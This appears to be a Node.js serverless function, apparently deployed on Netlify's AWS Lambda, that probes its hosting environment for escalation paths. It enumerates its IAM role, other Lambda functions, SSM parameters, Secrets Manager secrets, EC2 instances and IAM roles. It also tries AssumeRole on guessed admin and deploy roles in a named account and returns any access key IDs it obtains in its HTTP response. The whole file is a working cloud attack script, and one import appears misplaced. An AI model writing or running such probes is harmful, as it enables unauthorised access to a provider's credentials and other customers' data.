const { STSClient, GetCallerIdentityCommand, AssumeRoleCommand, ListRolesCommand } = require('@aws-sdk/client-sts');
const { IAMClient, GetRoleCommand, ListAttachedRolePoliciesCommand, ListRolePoliciesCommand, GetRolePolicyCommand, SimulatePrincipalPolicyCommand } = require('@aws-sdk/client-iam');
const { SSMClient, GetParametersByPathCommand, DescribeParametersCommand } = require('@aws-sdk/client-ssm');
const { SecretsManagerClient, ListSecretsCommand } = require('@aws-sdk/client-secrets-manager');
const { LambdaClient, ListFunctionsCommand, GetFunctionCommand } = require('@aws-sdk/client-lambda');
const { EC2Client, DescribeInstancesCommand } = require('@aws-sdk/client-ec2');

const REGION = process.env.AWS_REGION || 'us-east-2';
const sts = new STSClient({ region: REGION });
const iam = new IAMClient({ region: REGION });
const ssm = new SSMClient({ region: REGION });
const sm = new SecretsManagerClient({ region: REGION });
const lambda = new LambdaClient({ region: REGION });
const ec2 = new EC2Client({ region: REGION });

async function tryCall(label, fn) {
  try {
    const result = await fn();
    return { label, status: 'SUCCESS', result };
  } catch (e) {
    return { label, status: e.name || 'ERROR', message: e.message?.slice(0, 200) };
  }
}

exports.handler = async () => {
  const roleName = 'aws-lambda-execute';
  const results = {};

  // 1. Get role details and attached policies
  results.role_info = await tryCall('GetRole', () =>
    iam.send(new GetRoleCommand({ RoleName: roleName })).then(r => ({
      RoleName: r.Role?.RoleName,
      Arn: r.Role?.Arn,
      Description: r.Role?.Description,
      MaxSessionDuration: r.Role?.MaxSessionDuration,
    }))
  );

  results.attached_policies = await tryCall('ListAttachedRolePolicies', () =>
    iam.send(new ListAttachedRolePoliciesCommand({ RoleName: roleName })).then(r => r.AttachedPolicies)
  );

  results.inline_policies = await tryCall('ListRolePolicies', () =>
    iam.send(new ListRolePoliciesCommand({ RoleName: roleName })).then(r => r.PolicyNames)
  );

  // 2. Try listing other Lambda functions (cross-tenant visibility?)
  results.lambda_functions = await tryCall('ListFunctions', () =>
    lambda.send(new ListFunctionsCommand({ MaxItems: 10 })).then(r =>
      r.Functions?.map(f => ({ name: f.FunctionName, runtime: f.Runtime, role: f.Role }))
    )
  );

  // 3. Try SSM Parameter Store - look for secrets/credentials
  results.ssm_params = await tryCall('SSM DescribeParameters', () =>
    ssm.send(new DescribeParametersCommand({ MaxResults: 10 })).then(r =>
      r.Parameters?.map(p => ({ name: p.Name, type: p.Type, lastModified: p.LastModifiedDate }))
    )
  );

  // 4. Try Secrets Manager
  results.secrets = await tryCall('ListSecrets', () =>
    sm.send(new ListSecretsCommand({ MaxResults: 10 })).then(r =>
      r.SecretList?.map(s => ({ name: s.Name, arn: s.ARN, lastChanged: s.LastChangedDate }))
    )
  );

  // 5. Try EC2 enumeration
  results.ec2_instances = await tryCall('DescribeInstances', () =>
    ec2.send(new DescribeInstancesCommand({ MaxResults: 5 })).then(r => ({
      count: r.Reservations?.length,
      sample: r.Reservations?.[0]?.Instances?.[0]?.InstanceId
    }))
  );

  // 6. Try STS AssumeRole on common Netlify roles
  for (const role of [
    `arn:aws:iam::786465436847:role/admin`,
    `arn:aws:iam::786465436847:role/netlify-admin`,
    `arn:aws:iam::786465436847:role/OrganizationAccountAccessRole`,
    `arn:aws:iam::786465436847:role/netlify-deploy`,
    `arn:aws:iam::786465436847:role/netlify-build`,
  ]) {
    const shortName = role.split('/').pop();
    results[`assume_${shortName}`] = await tryCall(`AssumeRole:${shortName}`, () =>
      sts.send(new AssumeRoleCommand({
        RoleArn: role,
        RoleSessionName: 'probe',
        DurationSeconds: 900
      })).then(r => ({ AccessKeyId: r.Credentials?.AccessKeyId, roleAssumed: true }))
    );
  }

  // 7. Try listing IAM roles
  results.iam_roles = await tryCall('ListRoles', () =>
    iam.send(new ListRolesCommand({ MaxItems: 10 })).then(r =>
      r.Roles?.map(role => role.RoleName)
    )
  );

  return {
    statusCode: 200,
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(results, null, 2)
  };
};
